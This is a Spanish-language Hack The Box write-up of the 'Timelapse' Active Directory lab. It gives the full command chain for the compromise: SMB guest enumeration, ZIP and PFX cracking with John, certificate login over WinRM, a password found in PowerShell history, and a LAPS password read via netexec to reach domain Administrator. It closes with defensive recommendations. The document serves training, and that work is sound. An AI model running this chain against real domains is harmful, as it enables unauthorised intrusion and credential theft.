# Timelapse — Hack The Box

**Plataforma:** Hack The Box
**Dificultad:** 🟢 Fácil
**SO:** Windows (Active Directory)
**Autor de la máquina:** No confirmado en las capturas
**Fecha de resolución:** 2026
**Técnicas:** SMB anónimo (`guest`) · ZIP protegido con certificado `.pfx` filtrado · Cracking en cadena (ZIP → PFX) con John · Autenticación por certificado en WinRM · Historial de PowerShell con credencial en claro · BloodHound (`ReadLAPSPassword`) · **LAPS** → Administrator

---

## Índice
1. [Reconocimiento](#1-reconocimiento)
2. [Enumeración](#2-enumeración)
3. [Acceso inicial](#3-acceso-inicial)
4. [Obtención de shell](#4-obtención-de-shell)
   - [Escalada de privilegios](#escalada-de-privilegios)
5. [Post-explotación y flags](#5-post-explotación-y-flags)
6. [Lección aprendida y recomendaciones defensivas](#6-lección-aprendida-y-recomendaciones-defensivas)
7. [Flujo de ataque](#7-flujo-de-ataque)

---

## 1. Reconocimiento

```bash
ping -c 2 10.129.227.113
```

![](Imagenes/01-ping.png)

TTL 127 → sistema Windows.

Escaneo completo de puertos TCP:

```bash
nmap -sS -Pn -vvv --min-rate 5000 --open -n -p- -oN AllPorts 10.129.227.113
```

![](Imagenes/02-nmap-allports.png)

```bash
enum-nmap AllPorts
```

![](Imagenes/03-enum-nmap-herramienta-propia.png)

> 💡 17 puertos abiertos, incluyendo **53 (DNS), 88 (Kerberos), 135/139/445 (RPC/SMB), 389/636/3268/3269 (LDAP/LDAPS/GC), 464 (kpasswd), 5986 (WinRM sobre SSL)** — un controlador de dominio de Active Directory. El puerto **5986** (en vez del habitual 5985) indica que WinRM solo acepta conexiones **cifradas con TLS**.

Escaneo de versión y scripts por defecto:

```bash
nmap -sS -Pn -sCV -T5 -n -p53,88,135,139,389,445,464,593,636,3268,3269,5986,9389,49667,49673,49674,49695 -oN Ports 10.129.227.113
```

![](Imagenes/04-nmap-version-servicios-dominio-timelapse.png)

```
389/tcp open  ldap  Microsoft Windows Active Directory LDAP (Domain: timelapse.htb, Site: Default-First-Site-Name)
5986/tcp open  ssl/wsmans
ssl-cert: Subject: commonName=dc01.timelapse.htb
```

> 💡 Dominio **`timelapse.htb`**, controlador de dominio **`DC01`**.

Añadimos el dominio al `/etc/hosts`:

![](Imagenes/05-etc-hosts-timelapse.png)

## 2. Enumeración

```bash
kerbrute userenum --dc 10.129.227.113 --domain timelapse.htb /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```

![](Imagenes/06-kerbrute-userenum-guest-administrator.png)

Solo se confirman `guest` y `administrator` con una wordlist genérica — probamos acceso anónimo por SMB:

```bash
netexec smb 10.129.227.113 -u 'guest' -p '' --shares
```

![](Imagenes/07-netexec-smb-guest-shares.png)

```
[+] timelapse.htb\guest:
Shares READ
```

> 💡 El recurso **`Shares`** admite lectura con la cuenta `guest` (sin contraseña) — acceso anónimo real.

```bash
smbclient //10.129.227.113/Shares -U guest
cd Dev
get winrm_backup.zip
```

![](Imagenes/08-smbclient-shares-guest-descarga-winrm-backup-zip.png)

## 3. Acceso inicial

El ZIP está protegido con contraseña:

```bash
unzip winrm_backup.zip
```

![](Imagenes/09-unzip-winrm-backup-zip-password-incorrecta.png)

```bash
zip2john winrm_backup.zip > hash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

![](Imagenes/10-zip2john-hash.png)
![](Imagenes/11-john-zip-password-supremelegacy.png)

```
supremelegacy (winrm_backup.zip/legacyy_dev_auth.pfx)
```

```bash
unzip winrm_backup.zip
```

![](Imagenes/12-unzip-winrm-backup-correcto-pfx.png)

Dentro hay un fichero **`legacyy_dev_auth.pfx`**:

![](Imagenes/13-busqueda-que-es-pfx.png)

> 💡 Un `.pfx` (PKCS#12) es un contenedor cifrado que empaqueta un **certificado digital junto a su clave privada**, protegido además por su propia contraseña — distinta de la del ZIP que lo envolvía.

```bash
pfx2john legacyy_dev_auth.pfx > hashpfx
john --wordlist=/usr/share/wordlists/rockyou.txt hashpfx
```

![](Imagenes/14-pfx2john-john-password-thuglegacy.png)

```
thuglegacy (legacyy_dev_auth.pfx)
```

Con la contraseña del PFX extraemos el certificado y la clave privada por separado:

```bash
openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out key.pem -nodes
openssl pkcs12 -in legacyy_dev_auth.pfx -nokeys -out cert.pem
```

![](Imagenes/15-openssl-pkcs12-extraer-key-cert.png)

## 4. Obtención de shell

```bash
evil-winrm -i 10.129.227.113 -c cert.pem -k key.pem -S
```

![](Imagenes/16-evil-winrm-cert-key-login-legacyy.png)

> 💡 WinRM, al estar configurado sobre SSL (puerto 5986), acepta **autenticación por certificado de cliente** en lugar de usuario/contraseña — el certificado del fichero `.pfx` identifica a la cuenta `legacyy`.

```
cd Desktop
ls
```

![](Imagenes/17-user-txt-legacyy-desktop.png)

`user.txt` (34 bytes) confirmado — primera flag.

## Escalada de privilegios

Revisamos el historial de PowerShell del usuario:

```powershell
(Get-PSReadLineOption).HistorySavePath
cd C:\Users\legacyy\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine
type ConsoleHost_history.txt
```

![](Imagenes/18-consolehost-history-password-svc-deploy.png)

```
$p = ConvertTo-SecureString 'E3R$Q62^12p7PLlC%KWaxuaV' -AsPlainText -Force
$c = New-Object System.Management.Automation.PSCredential ('svc_deploy', $p)
```

> 💡 El historial de comandos de PowerShell guarda, en texto plano, **cada línea tecleada en la sesión** — incluidas contraseñas usadas al construir objetos `PSCredential` para pruebas o despliegues. Aquí queda expuesta la contraseña de otra cuenta de dominio, `svc_deploy`.

```bash
netexec winrm 10.129.227.113 -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV'
```

![](Imagenes/19-netexec-winrm-svc-deploy-pwn3d.png)

```
WINRM-SSL [+] timelapse.htb\svc_deploy:E3R$Q62^12p7PLlC%KWaxuaV (Pwn3d!)
```

Recolectamos el dominio con BloodHound usando esa credencial:

```bash
bloodhound-python -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV' -d timelapse.htb -ns 10.129.227.113 -c All --zip
```

![](Imagenes/20-bloodhound-python-recoleccion.png)

Al cargarlo en BloodHound, `svc_deploy` pertenece al grupo **`LAPS_Readers`**, que tiene **`ReadLAPSPassword`** sobre `DC01`:

![](Imagenes/21-bloodhound-svc-deploy-laps-readers-readlapspassword-dc01.png)

> 💡 **LAPS** (Local Administrator Password Solution) almacena en un atributo de AD la contraseña del administrador local de cada equipo, rotándola periódicamente. El grupo `LAPS_Readers` tiene permiso explícito para **leer** esa contraseña — si `svc_deploy` pertenece a ese grupo, puede recuperar la contraseña del administrador local de `DC01` directamente desde LDAP.

![](Imagenes/22-busqueda-hacktricks-laps.png)

```bash
netexec ldap 10.129.227.113 -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV' -M laps
```

![](Imagenes/23-netexec-ldap-laps-password-dc01.png)

```
Computer:DC01$ User: Password:4pc7HB354]N35z2h3,s[X-&#
```

```bash
netexec winrm 10.129.227.113 -u 'administrator' -p '4pc7HB354]N35z2h3,s[X-&#'
```

![](Imagenes/24-netexec-winrm-administrator-pwn3d.png)

```
WINRM-SSL [+] timelapse.htb\administrator:4pc7HB354]N35z2h3,s[X-&# (Pwn3d!)
```

> 💡 La contraseña de administrador local gestionada por LAPS para `DC01` coincide con la cuenta de dominio **Administrator** — un controlador de dominio es, a la vez, su propio "equipo local", así que el administrador local de la máquina es efectivamente el Administrator del dominio.

```bash
evil-winrm -u 'administrator' -p '4pc7HB354]N35z2h3,s[X-&#' -i 10.129.227.113 -S
```

![](Imagenes/25-evil-winrm-administrator-whoami-priv.png)

## 5. Post-explotación y flags

```
cd C:\Users\TRX\Desktop
ls
```

![](Imagenes/26-evil-winrm-trx-desktop-root-txt.png)

`root.txt` (34 bytes) confirmado en el escritorio del perfil `TRX` — compromiso total del dominio acreditado.

## 6. Lección aprendida y recomendaciones defensivas

| Vulnerabilidad | Dónde | Impacto |
|----------------|-------|---------|
| Recurso SMB `Shares` legible de forma anónima (`guest`) | Puerto 445 | Filtración de un backup con un certificado de autenticación |
| Certificado cliente (`.pfx`) con contraseñas débiles (ZIP y PFX) crackeables con diccionario | `legacyy_dev_auth.pfx` | Permite autenticarse por certificado como `legacyy` sin conocer su contraseña de dominio |
| Credencial en texto plano en el historial de PowerShell | `ConsoleHost_history.txt` | Filtra la contraseña de la cuenta `svc_deploy` |
| Pertenencia innecesaria al grupo `LAPS_Readers` | `svc_deploy` | Permite leer la contraseña de administrador local gestionada por LAPS de cualquier equipo en su alcance, incluido el propio DC |

- Nunca dejar recursos SMB legibles de forma anónima, ni siquiera "solo lectura"; auditar qué comparte cada host sin autenticación.
- No almacenar certificados/backups de autenticación en recursos compartidos accesibles; si es imprescindible, usar contraseñas robustas y no reutilizables por diccionario.
- Limpiar o deshabilitar el historial de PowerShell (`Remove-Item (Get-PSReadLineOption).HistorySavePath` o `Set-PSReadLineOption -HistorySaveStyle SaveNothing`) en cuentas usadas para tareas administrativas con credenciales sensibles.
- Restringir estrictamente la pertenencia a grupos con `ReadLAPSPassword` a cuentas y equipos que realmente lo necesiten — incluir cuentas de servicio en ese grupo expone en la práctica todas las contraseñas de administrador local gestionadas por LAPS.

## 7. Flujo de ataque

```mermaid
flowchart TD
    A["Enumerar SMB con sesión\nanónima/guest"] --> B{"¿Hay algún recurso\nlegible sin autenticación?"}
    B -- no --> Z["Buscar otro vector"]
    B -- sí --> C["Descargar y revisar su\ncontenido (backups,\nficheros de desarrollo)"]
    C --> D{"¿Contiene un ZIP o\ncontenedor protegido con\ncontraseña?"}
    D -- no --> Z
    D -- sí --> E["Extraer el hash y\ncrackearlo con John"]
    E --> F{"¿El contenido es a su vez\nun certificado .pfx\ntambién protegido?"}
    F -- sí --> E
    F -- no --> G["Usar la credencial\nobtenida"]
    G --> H["Autenticarse en WinRM\ncon certificado cliente"]
    H --> I["Revisar el historial de\nPowerShell del usuario"]
    I --> J{"¿Contiene una credencial\nde otra cuenta?"}
    J -- no --> Z
    J -- sí --> K["Validar la credencial y\nrecolectar el dominio\ncon BloodHound"]
    K --> L{"¿La cuenta pertenece a un\ngrupo con ReadLAPSPassword?"}
    L -- no --> Z
    L -- sí --> M["Leer la contraseña LAPS\ndel administrador local\nvía LDAP"]
    M --> N{"¿El equipo objetivo\nes el propio DC?"}
    N -- sí --> O["La contraseña local\nequivale a la de\nAdministrator de dominio"]
    O --> P["Compromiso total"]
```

> 💡 **El porqué de cada paso:** esta máquina encadena dos cracks sucesivos (ZIP → PFX) antes de llegar a un acceso real, y luego repite el mismo patrón de "filtración en texto plano" visto en otras máquinas —esta vez en el historial de comandos en vez de un fichero de configuración—. El giro final es específico de entornos con LAPS: cuando el objetivo de la cadena de abuso es el propio controlador de dominio, leer su contraseña de "administrador local" es, en la práctica, leer la contraseña de Administrator del dominio completo.

---

*Writeup por [Arabot](https://github.com/Caan31) · Hack The Box · 2026*
*¿Te ha ayudado? Dale una ⭐ al repositorio.*
